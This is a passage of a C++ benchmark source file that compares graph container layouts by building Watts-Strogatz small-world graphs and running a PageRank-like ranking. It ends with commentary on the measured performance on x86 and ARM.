        if (from == to) return; // Skip self-loop
        edges_.emplace(from, to, weight);
        edges_.emplace(to, from, weight);
    }

    std::optional<edge_weight_t> get_edge(vertex_id_t from, vertex_id_t to) const noexcept {
        if (auto it = edges_.find(edge_t {from, to, 0.0f}); it != edges_.end()) return it->weight;
        return std::nullopt;
    }

    void remove_edge(vertex_id_t from, vertex_id_t to) noexcept {
        edges_.erase(vertex_ids_t(from, to));
        edges_.erase(vertex_ids_t(to, from));
    }

    void compact() noexcept(false) {
        // Erasing does not trigger a rehash, so we do it manually:
        edges_.rehash(0);
    }

    template <typename visitor_type_>
    void for_edges(vertex_id_t from, visitor_type_ visitor) const noexcept {
        auto [begin, end] = edges_.equal_range(from);
        for (auto it = begin; it != end; ++it) visitor(it->from, it->to, it->weight);
    }
};

/**
 *  Now we have 3 fairly generic implementations that will behave differently based on
 *  the underlying associative container, memory allocator used, the shape of the graph,
 *  and countless other parameters!
 *
 *  Let's consider a Small World graph of a community of 2'500 people, a typical upper
 *  bound for what is considered a "village", with roughly 200 connections per person,
 *  the Dunbar's number.
 */
constexpr std::size_t graph_vertices_count_k = 2'500;
constexpr std::size_t graph_vertices_degree_k = 200;

enum class graph_allocation_mode_t { global_k, arena_k };
enum class graph_compaction_mode_t { disabled_k, enabled_k };
enum class execution_mode_t { serial_k, parallel_k };

#include <cassert> // `assert`
#include <random>  // `std::mt19937_64`
#include <span>    // `std::span`

/**
 *  @brief Generates a Watts-Strogatz small-world graph forming a ring lattice
 *      with `k` neighbors per vertex and rewiring probability `p`.
 *
 *  @param[out] graph The graph to be generated.
 *  @param[inout] generator Random number generator to be used.
 *  @param[in] vertices Node IDs to be used in the graph.
 *  @param[in] k Number of neighbors per vertex.
 *  @param[in] p Rewiring probability to modify the initial ring lattice, default 0.1.
 */
template <typename graph_type_>
void watts_strogatz(                                //
    graph_type_ &graph, std::mt19937_64 &generator, // Mutable in/out parameters
    std::span<vertex_id_t const> vertices,          // Immutable input parameters
    std::size_t const k, float const p = 0.1f) {    // Configuration parameters

    auto const n = vertices.size();
    assert(k < n && "k should be smaller than n");
    assert(k % 2 == 0 && "k should be even for symmetrical neighbors");

    // We'll use a Mersenne Twister random number generator,
    // reusing it for different distributions.
    std::uniform_real_distribution<float> distribution_probability(0.0f, 1.0f);
    std::uniform_real_distribution<edge_weight_t> distribution_weight(0.0f, 1.0f);
    std::uniform_int_distribution<vertex_id_t> distribution_vertices(0, static_cast<vertex_id_t>(n - 1));

    // The ring lattice has `n * (k / 2)` edges if we only add `j>i`.
    // Then each edge is stored twice in adjacency for undirected.
    graph.reserve({n, n * k});

    // Build the initial ring lattice:
    for (std::size_t i = 0; i < n; ++i) {
        // Connect `i` to `{i+1, i+2, ... (i + k/2) % n}
        for (std::size_t offset = 1; offset <= k / 2; ++offset) {
            std::size_t j = (i + offset) % n;
            if (j <= i) continue; // If j < i, it will come up in its own iteration
            edge_weight_t w = distribution_weight(generator);
            graph.upsert_edge(vertices[i], vertices[j], w);
        }
    }

    // Rewire edges with probability `p`
    for (std::size_t i = 0; i < n; ++i) {
        for (std::size_t offset = 1; offset <= k / 2; ++offset) {
            std::size_t j = (i + offset) % n;
            if (j <= i) continue; // If j < i, it will come up in its own iteration
            // With probability `p`, remove `(i, j)` and add some new `(i, m)`
            if (distribution_probability(generator) >= p) continue;
            // Remove the old edge `(i, j)`
            graph.remove_edge(vertices[i], vertices[j]);
            vertex_id_t m;
            do { m = distribution_vertices(generator); } while (graph.get_edge(vertices[i], vertices[m]));
            edge_weight_t w = distribution_weight(generator);
            graph.upsert_edge(vertices[i], vertices[m], w);
        }
    }
}

/**
 *  @brief Produces a non-repeating sorted (monotonically increasing) sequence of vertex IDs.
 *  @param[in] size The number of unique vertex IDs to generate.
 */
std::vector<vertex_id_t> make_vertex_ids(std::mt19937_64 &generator, std::size_t size) noexcept(false) {
    std::set<vertex_id_t> ids;
    std::uniform_int_distribution<vertex_id_t> distribution(0, std::numeric_limits<vertex_id_t>::max());
    while (ids.size() < size) ids.insert(distribution(generator));
    return {ids.begin(), ids.end()};
}

template <                       //
    execution_mode_t execution_, //
    typename graph_type_>        // This parameter can be inferred, so put it last ;)

void page_rank(                                                        //
    graph_type_ const &graph, std::span<vertex_id_t const> vertex_ids, //
    std::span<float> old_scores, std::span<float> new_scores,          //
    std::size_t const iterations, float const damping = 0.85f) {

    std::size_t iterations_left = iterations;
    while (iterations_left--) {
        float total_score = 0.0f;
        for (std::size_t i = 0; i < vertex_ids.size(); ++i) {
            vertex_id_t vertex_id = vertex_ids[i];
            float &old_score = old_scores[i];
            float &new_score = new_scores[i];
            float replacing_score = 0.0f;
            graph.for_edges(vertex_id, [&](vertex_id_t from, vertex_id_t to, edge_weight_t weight) {
                std::size_t j = std::lower_bound(vertex_ids.begin(), vertex_ids.end(), to) - vertex_ids.begin();
                replacing_score += old_scores[j] * weight;
            });
            new_score = replacing_score;
            total_score += replacing_score;
        }
        // Normalize the scores and apply damping
        for (std::size_t i = 0; i < vertex_ids.size(); ++i)
            new_scores[i] = (1.0f - damping) + damping * new_scores[i] / total_score;
        std::swap(old_scores, new_scores);
    }
}

/**
 *  @brief Benchmarks building a Watts-Strogatz small-world graph.
 *
 *  @tparam allocation_mode_ Do we allocate from the default global allocator or an arena?
 *  @tparam compaction_mode_ Do we compact the graph after construction or not?
 *
 *  @param[out] graph The graph to be generated.
 *  @param[inout] generator Random number generator to be used.
 *  @param[in] vertices Node IDs to be used in the graph.
 *  @param[in] k Number of neighbors per vertex.
 *  @param[in] p Rewiring probability to modify the initial ring lattice.
 */
template <                                                                    //
    typename graph_type_,                                                     //
    graph_allocation_mode_t allocation_ = graph_allocation_mode_t::global_k,  //
    graph_compaction_mode_t compaction_ = graph_compaction_mode_t::disabled_k //
    >

static void graph_make(bm::State &state) {

    // Seed all graph types identically
    std::mt19937_64 generator(42);
    std::vector<vertex_id_t> vertex_ids = make_vertex_ids(generator, graph_vertices_count_k);
    std::vector<float> old_scores(graph_vertices_count_k, 1.0f);
    std::vector<float> new_scores(graph_vertices_count_k, 0.0f);

    for (auto _ : state) {
        graph_type_ graph;
        graph.reserve({graph_vertices_count_k, graph_vertices_count_k * graph_vertices_degree_k});
        watts_strogatz(graph, generator, vertex_ids, graph_vertices_degree_k, 0.1f);
    }
}

using graph_unordered_maps = basic_graph_unordered_maps<>;
using graph_map = basic_graph_map<>;
using graph_flat_set = basic_graph_flat_set<>;

/**
 *  Let's imagine a Small World graph of a community of 2'500 people, a typical upper
 *  bound for what is considered a village, with roughly 200 connections per person,
 *  the Dunbar's number.
 */
BENCHMARK(graph_make<graph_unordered_maps>)
    ->MinTime(10)
    ->Name("graph_make<std::unordered_maps>")
    ->Unit(bm::kMicrosecond);
BENCHMARK(graph_make<graph_map>)->MinTime(10)->Name("graph_make<std::map>")->Unit(bm::kMicrosecond);
BENCHMARK(graph_make<graph_flat_set>)->MinTime(10)->Name("graph_make<absl::flat_set>")->Unit(bm::kMicrosecond);

template <                                                                     //
    typename graph_type_,                                                      //
    graph_allocation_mode_t allocation_ = graph_allocation_mode_t::global_k,   //
    graph_compaction_mode_t compaction_ = graph_compaction_mode_t::disabled_k, //
    execution_mode_t execution_ = execution_mode_t::serial_k                   //
    >

static void graph_rank(bm::State &state) {

    // Seed all graph types identically
    std::mt19937_64 generator(42);
    std::vector<vertex_id_t> vertex_ids = make_vertex_ids(generator, graph_vertices_count_k);
    std::vector<float> old_scores(graph_vertices_count_k, 1.0f);
    std::vector<float> new_scores(graph_vertices_count_k, 0.0f);

    // Build once
    graph_type_ graph;
    graph.reserve({graph_vertices_count_k, graph_vertices_count_k * graph_vertices_degree_k});
    watts_strogatz(graph, generator, vertex_ids, graph_vertices_degree_k, 0.1f);

    // Rank many times, with an even number of iterations per cycle to account for score swaps
    for (auto _ : state) { page_rank<execution_>(graph, vertex_ids, old_scores, new_scores, 2); }
}

/**
 *  Now let's rank those villagers, using the PageRank-like algorithm.
 */
BENCHMARK(graph_rank<graph_unordered_maps>)
    ->MinTime(10)
    ->Name("graph_rank<std::unordered_maps>")
    ->Unit(bm::kMicrosecond);
BENCHMARK(graph_rank<graph_map>)->MinTime(10)->Name("graph_rank<std::map>")->Unit(bm::kMicrosecond);
BENCHMARK(graph_rank<graph_flat_set>)->MinTime(10)->Name("graph_rank<absl::flat_set>")->Unit(bm::kMicrosecond);

/**
 *  After benchmarking on both x86 and ARM architectures, we can draw several
 *  interesting conclusions about our three graph implementations:
 *
 *  1. For graph construction (`graph_make`):
 *     - `std::unordered_map` consistently outperforms other containers, being ~2x faster
 *       than `std::map` on x86, though only ~1.3x on an M5 Pro. This aligns with its
 *       O(1) insertion time.
 *     - `absl::flat_hash_set` falls between the two on x86, ~40% behind `std::unordered_map`,
 *       but is the slowest of the three to build on an M5 Pro, ~80% behind.
 *
 *  2. For the Page-Rank algorithm (`graph_rank`):
 *     - `absl::flat_hash_set` absolutely dominates, being ~150x faster than `std::unordered_map`
 *       on x86 and ~190x faster on an M5 Pro! This validates our custom hash function strategy.
 *     - `std::map` shrinks its gap with `std::unordered_map` during ranking, and on the M5 Pro
 *       overtakes it outright, likely due to its cache-friendly tree traversal patterns.
 *
 *  What we've learned:
 *
 *  - For read-heavy workloads using flat memory layouts, `absl::flat_hash_set` is king.
 *  - Custom hash functions combined with transparent comparators are key to building efficient
 *    large-scale systems, like databases and recommendation engines.
 */

#pragma endregion // Trees, Graphs, and Data Layouts

#pragma region Smart Pointers

/**
 *  More often than not, people allocate nodes of graphs or trees individually,
 *  never considering @b implicit or @b succinct data-structures, as alternatives.
 */

#include <memory> // `std::unique_ptr`, `std::shared_ptr`, `std::weak_ptr`

#pragma endregion // Smart Pointers

#pragma endregion // - Structures, Tuples, ADTs, AOS, SOA
